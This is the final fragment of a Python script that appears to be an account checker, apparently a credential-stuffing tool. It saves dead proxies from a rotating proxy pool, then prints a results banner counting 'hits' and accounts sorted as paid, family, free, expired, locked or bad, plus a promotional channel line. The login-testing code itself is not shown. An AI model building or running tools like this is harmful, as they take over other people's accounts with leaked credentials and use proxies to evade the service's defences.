            with open(DEADPOOL_FILE, "w", encoding="utf-8") as f:
                now = time.time()
                with pool._lock:
                    for p, st in pool._state.items():
                        if st["until"] > now:
                            f.write(p + "\n")
        except Exception:
            pass

    print("\n")
    print(c("  ╔══════════════════════════════════════════════╗", GREEN))

    def boxline(text, color=LGREEN, w=46):
        print(c("  ║", GREEN) + c(text.center(w), color) + c("║", GREEN))

    boxline(f"   DONE  ·  {len(hits)} hits  ·  {elapsed:.1f}s")
    boxline(f"   checked {checked}  ·  remaining {remaining}", GREY)
    boxline(f"   paid {status.hits}  ·  family {status.family}  ·  free {status.free}  ·  exp {status.expired}", GREY)
    boxline(f"   locked {status.locked}  ·  bad {status.bad}  ·  err {status.err}", GREY)
    boxline(f"   pool healthy {healthy}/{len(proxy_list) if proxy_list else 0}", GREY)
    boxline(f"   results saved to: {RESULTS_DIR}/", GREY)
    boxline(f"   Channel: {CNN}", CYAN)
    print(c("  ╚══════════════════════════════════════════════╝", GREEN))
    print()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(c(f"\n\n  stopped by user. progress preserved in {UNCHECKED_FILE}.\n", YEL))